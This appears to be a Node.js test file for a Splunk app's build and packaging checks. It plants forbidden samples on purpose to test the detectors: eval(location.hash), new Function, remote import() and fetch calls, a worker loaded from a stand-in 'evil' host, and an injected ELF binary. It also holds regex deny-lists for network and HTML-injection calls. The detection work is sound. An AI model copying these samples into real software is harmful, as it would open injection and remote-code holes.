// Builder D: the build and the Splunk package. The bundles must be free of dynamic code and remote
// loads, the .spl must be byte-for-byte reproducible, and tools/check_package.mjs must catch the
// problems AppInspect would (planted here on purpose).
import test from "node:test";
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { readFileSync, writeFileSync, mkdtempSync, existsSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, dirname } from "node:path";
import { fileURLToPath } from "node:url";

import { collect, makeSpl, readSpl, parseConf, checkVersions, APP } from "../package.mjs";
import { checkPackage, summarise } from "../tools/check_package.mjs";
import { forbiddenIn, badWorkers, strayIps, ipInRanges, urlHosts, joinContinuations, cisaTables, strayIpsCisa, urlHostsCisa } from "../tools/rules.mjs";
import { appVersion, WORKER_SHELL } from "../build.mjs";

const HERE = dirname(fileURLToPath(import.meta.url));
const UI = join(HERE, "..");
const SPLUNK = join(UI, "..");
const APP_DIR = join(SPLUNK, "app", APP);
const PAGES = join(APP_DIR, "appserver", "static", "pages");

const node = (args, env = {}) => execFileSync(process.execPath, args, { cwd: UI, encoding: "utf8", env: { ...process.env, ...env }, maxBuffer: 1 << 26 });

let built = false;
function ensureBuilt() {
  if (!built) { node(["build.mjs"]); built = true; }
}

test("forbidden-code rules catch planted samples and pass clean code", () => {
  const bad = {
    "eval()": "x = eval(src)",
    "new Function": "f = new Function('a', 'return a')",
    "Function(string)": "Function(\"return this\")()",
    "string timer": "setTimeout(\"alert(1)\", 5)",
    "document.write": "document.write('<p>')",
    "blob: URL literal": "u = 'blob:https://x/1'",
    "data: script": "s.src = 'data:text/javascript,1'",
    importScripts: "importScripts('a.js')",
    instantiateStreaming: "WebAssembly.instantiateStreaming(r)",
    "remote import()": "import('https://cdn.example.com/x.js')",
    "external fetch": "fetch('https://cdn.example.com/a')",
    SharedWorker: "new SharedWorker('w.js')",
    "service worker": "navigator.serviceWorker.register('/sw.js')",
  };
  for (const [name, code] of Object.entries(bad)) {
    const hits = forbiddenIn(code);
    assert.ok(hits.some((h) => h.startsWith(name)), `${name} not caught in ${code}: ${hits}`);
  }
  // an esbuild line break (backslash-newline) inside a string must not hide a hit
  assert.ok(forbiddenIn("u = 'blo\\\nb:https://x/1'").length === 1);
  assert.equal(joinContinuations('"mod\\\nule"'), '"module"');
  for (const ok of ["obj.eval(x)", "retrieval(x)", "fetch('./data.json')", "setTimeout(fn, 5)", "fetch(`${base}x`)"]) {
    assert.deepEqual(forbiddenIn(ok), [], ok);
  }
});

test("only the app's own module worker may be started", () => {
  assert.deepEqual(badWorkers('new Worker(`${base}engine.worker.mjs`, {type: "module", name: "render"})'), []);
  assert.deepEqual(badWorkers('new Worker(`${base}engine.worker.mjs`, {type: "mod\\\nule"})'), []);
  assert.equal(badWorkers("new Worker('https://evil/x.js')").length, 1);
  assert.equal(badWorkers("new Worker(url)").length, 1);
  assert.equal(badWorkers('new Worker(`${base}engine.worker.mjs`)').length, 1, "classic workers are refused");
});

test("IP and host rules", () => {
  assert.equal(ipInRanges("203.0.113.150"), true);
  assert.equal(ipInRanges("10.1.2.3"), true);
  assert.equal(ipInRanges("172.31.0.1"), true);
  assert.equal(ipInRanges("172.32.0.1"), false);
  assert.equal(ipInRanges("8.8.8.8"), false);
  assert.deepEqual(strayIps("a 198.51.100.7 b 8.8.4.4 c 1.2.3"), ["8.8.4.4"]);
  assert.deepEqual([...urlHosts("x='https://cdn.example.com/a.js' y='http://www.w3.org/2000/svg'")].sort(), ["cdn.example.com", "www.w3.org"]);
});

test("CISA tables: their addresses and hosts are allowed only next to the table digest", () => {
  const tables = cisaTables(join(UI, "src", "engine", "generated"));
  assert.ok(tables.length >= 1);
  const t = tables[0];
  const ip = [...t.ips][0];
  assert.ok(ip && !ipInRanges(ip));
  assert.deepEqual(strayIpsCisa(`x ${ip} y`, tables), [ip], "no digest: flagged");
  assert.deepEqual(strayIpsCisa(`x ${ip} y ${t.digest}`, tables), []);
  assert.deepEqual(strayIpsCisa(`x ${ip} y ${t.prefix}@${t.digest.slice(0, 12)}`, tables), []);
  assert.deepEqual(strayIpsCisa(`8.8.4.4 ${t.digest}`, tables), ["8.8.4.4"], "unlisted addresses still flagged");
  const host = [...t.hosts][0];
  assert.deepEqual([...urlHostsCisa(`https://${host}/a`, tables)], [host]);
  assert.deepEqual([...urlHostsCisa(`https://${host}/a ${t.digest} https://cdn.example.com/x`, tables)], ["cdn.example.com"]);
});

test("conf parsing and version checks", () => {
  const conf = parseConf("# c\n[id]\nname = webprint\nversion = 0.1.0\n\n[ui]\nlabel = Webprint\n");
  assert.equal(conf.id.version, "0.1.0");
  assert.equal(conf.ui.label, "Webprint");
  const text = readFileSync(join(APP_DIR, "default", "app.conf"), "utf8");
  const pkg = JSON.parse(readFileSync(join(UI, "package.json"), "utf8"));
  assert.deepEqual(checkVersions(text, pkg.version).errors, []);
  assert.ok(checkVersions(text, "9.9.9").errors.length > 0);
  assert.equal(appVersion(text), pkg.version);
});

test("the build writes the three bundles, the worker shell and the notices, with no forbidden code", () => {
  ensureBuilt();
  assert.equal(readFileSync(join(PAGES, "engine.worker.mjs"), "utf8"), WORKER_SHELL);
  for (const f of ["webprint.js", "engine.host.mjs"]) {
    const text = readFileSync(join(PAGES, f), "utf8");
    assert.deepEqual(forbiddenIn(text), [], f);
    assert.deepEqual(badWorkers(text), [], f);
    assert.ok(/^[\x09\x0a\x0d\x20-\x7e]*$/.test(text), `${f} is ASCII`);
    assert.deepEqual(strayIpsCisa(text, cisaTables(join(UI, "src", "engine", "generated"))), [],
      `${f} has no IP literals outside documentation and private ranges (and the bundled CISA table's)`);
  }
  const notices = readFileSync(join(APP_DIR, "THIRD-PARTY-NOTICES.txt"), "utf8");
  const used = JSON.parse(readFileSync(join(SPLUNK, "dist", "bundle-packages.json"), "utf8")).packages;
  for (const p of used) assert.ok(notices.includes(p.name ?? p), `notices name ${p.name ?? p}`);
});

test("the .spl is reproducible, 644/755, owned by 0:0, and passes check_package", () => {
  ensureBuilt();
  const a = mkdtempSync(join(tmpdir(), "wp-d-a-")), b = mkdtempSync(join(tmpdir(), "wp-d-b-"));
  node(["package.mjs", "--out", a], { SOURCE_DATE_EPOCH: "1765000000" });
  node(["package.mjs", "--out", b], { SOURCE_DATE_EPOCH: "1765000000" });
  const version = appVersion();
  const fa = join(a, `${APP}-${version}.spl`), fb = join(b, `${APP}-${version}.spl`);
  assert.ok(readFileSync(fa).equals(readFileSync(fb)), "two packages from the same tree are identical");
  const entries = readSpl(readFileSync(fa));
  assert.ok(entries.length > 10);
  for (const e of entries) {
    assert.ok(e.path.startsWith(`${APP}/`), e.path);
    assert.equal(e.mode, e.type === "5" ? 0o755 : 0o644, e.path);
    assert.equal(e.uid, 0); assert.equal(e.gid, 0);
    assert.equal(e.mtime, 1765000000);
    assert.ok(!e.path.split("/").some((s) => s.startsWith(".")), `hidden: ${e.path}`);
    assert.ok(!/\/local(\/|$)|local\.meta$/.test(e.path), e.path);
  }
  const meta = JSON.parse(readFileSync(join(SPLUNK, "dist", "bundle-packages.json"), "utf8")).packages;
  const res = checkPackage(fa, { bundlePackages: meta });
  const s = summarise(res);
  assert.equal(s.fail, 0, res.filter((r) => r.status === "FAIL").map((r) => `${r.check}: ${r.detail}`).join("\n"));
});

test("check_package fails a package with planted problems", () => {
  ensureBuilt();
  const { entries } = collect(APP_DIR);
  const add = (path, text) => entries.push({ path: `${APP}/${path}`, dir: false, data: Buffer.from(text) });
  add("default/inputs.conf", "[script://./bin/x.py]\n");
  add("default/web.conf", "[settings]\n");
  add("appserver/static/pages/extra.js", "eval(location.hash)");
  add("appserver/static/evil.js", "fetch('https://cdn.example.com/x')");
  add("bin/tool", "\x7fELF\x02\x01\x01");
  add(".hidden", "x");
  entries.sort((x, y) => (x.path < y.path ? -1 : x.path > y.path ? 1 : 0));
  const dir = mkdtempSync(join(tmpdir(), "wp-d-bad-"));
  const file = join(dir, "bad.spl");
  writeFileSync(file, makeSpl(entries, 0).spl);
  const res = checkPackage(file);
  const failed = res.filter((r) => r.status === "FAIL").map((r) => `${r.check} ${r.detail}`).join("\n");
  for (const needle of ["inputs.conf", "web.conf", "extra.js", "eval", "bin/tool", ".hidden"]) {
    assert.ok(failed.includes(needle), `no failure mentions ${needle}:\n${failed}`);
  }
});

test("appinspect.sh exists and is a POSIX shell script", () => {
  const p = join(UI, "tools", "appinspect.sh");
  assert.ok(existsSync(p));
  const text = readFileSync(p, "utf8");
  assert.match(text, /^#!\/bin\/sh/);
  assert.match(text, /--included-tags "\$tags"/);
  execFileSync("sh", ["-n", p]);
});

test("the time lapse and graph filter code: in the bundle, no dynamic code, no network, no inline handlers, no storage", () => {
  ensureBuilt();
  const SRC = join(UI, "src", "ui");
  const files = ["components/IpTimelapse.jsx", "model/timeline.js", "model/graphfilter.js", "model/ips.js", "views/graph.jsx", "views/ips.jsx", "views/investigate.jsx", "charts.jsx"];
  for (const f of files) {
    const text = readFileSync(join(SRC, f), "utf8");
    assert.deepEqual(forbiddenIn(text), [], f);
    // no request of its own (every query goes through the engine's view methods), no HTML strings
    // or inline handlers (JSX handlers are camelCase props, never an on...= attribute), nothing kept in the browser's storage (no addresses in localStorage)
    for (const re of [/\bfetch\s*\(/, /XMLHttpRequest/, /\bWebSocket\b/, /sendBeacon/, /\bEventSource\b/, /innerHTML|outerHTML|insertAdjacentHTML|dangerouslySetInnerHTML/,
      /setAttribute\(\s*["']on/i, /\son[a-z]+\s*=\s*["'{]/, /\blocalStorage\b|\bsessionStorage\b|\bindexedDB\b/, /\bnew\s+Function\b/]) {
      assert.ok(!re.test(text), `${f}: ${re}`);
    }
  }
  // the built page carries both features (the package test of the .spl covers this bundle)
  const page = readFileSync(join(PAGES, "webprint.js"), "utf8");
  for (const s of ["Time lapse of ", "Some graph filters in the link were not valid and were ignored.", "Lay out filtered set", "Use Find or the Table view to reach nodes by keyboard."]) {
    assert.ok(page.includes(s), `webprint.js has "${s}"`);
  }
});

test("the IP allow-list code: in the bundles, no dynamic code, no network, no inline handlers, no web storage, no new package file", () => {
  ensureBuilt();
  const SRC = join(UI, "src");
  const files = ["ui/components/Allowlist.jsx", "ui/model/allowlist.js", "engine/allowlist.js", "ui/views/data.jsx",
    "ui/views/ips.jsx", "ui/views/investigate.jsx", "ui/views/anomalies.jsx", "ui/views/overview.jsx", "ui/views/campaigns.jsx"];
  for (const f of files) {
    const text = readFileSync(join(SRC, f), "utf8");
    assert.deepEqual(forbiddenIn(text), [], f);
    // every change goes through the engine worker (no request, no REST endpoint), reasons and
    // imported files are text nodes only (no HTML strings), and the list is never kept in web storage
    for (const re of [/\bfetch\s*\(/, /XMLHttpRequest/, /\bWebSocket\b/, /sendBeacon/, /\bEventSource\b/, /innerHTML|outerHTML|insertAdjacentHTML|dangerouslySetInnerHTML/,
      /setAttribute\(\s*["']on/i, /\son[a-z]+\s*=\s*["'{]/, /\blocalStorage\b|\bsessionStorage\b|\bindexedDB\b/, /\bnew\s+Function\b/, /\beval\s*\(/]) {
      assert.ok(!re.test(text), `${f}: ${re}`);
    }
  }
  // the engine keeps the list in its own storage file, and the RPCs are worker methods
  const engine = readFileSync(join(SRC, "engine", "index.js"), "utf8");
  assert.match(engine, /"settings\/allowlist\.json"/);
  assert.ok(!/\b(?:local|session)Storage\s*(?:\.\s*(?:getItem|setItem|removeItem|clear|key)\b|\[)/.test(engine), "engine/index.js uses no web storage");
  const host = readFileSync(join(SRC, "worker", "host.js"), "utf8");
  for (const m of ["allowlistGet", "allowlistPreview", "allowlistSet", "allowlistExport", "allowlistApply"]) assert.ok(host.includes(`"${m}"`), `host.js lists ${m}`);
  // the built bundles carry the feature (the package test of the .spl covers these files)
  // (esbuild's lineLimit may split a literal with a line continuation, so join them first)
  const page = joinContinuations(readFileSync(join(PAGES, "webprint.js"), "utf8"));
  for (const s of ["Allow-list this IP", "IP allow-list"]) assert.ok(page.includes(s), `webprint.js has "${s}"`);
  const eng = joinContinuations(readFileSync(join(PAGES, "engine.host.mjs"), "utf8"));
  for (const s of ["settings/allowlist.json", "allowlistExport"]) assert.ok(eng.includes(s), `engine.host.mjs has "${s}"`);
  // no file of its own in the app: no conf, lookup, REST handler or fixture
  const paths = collect(APP_DIR).entries.map((e) => e.path);
  assert.ok(!paths.some((p) => /allow-?list|whitelist/i.test(p)), paths.filter((p) => /allow-?list|whitelist/i.test(p)).join(", "));
});
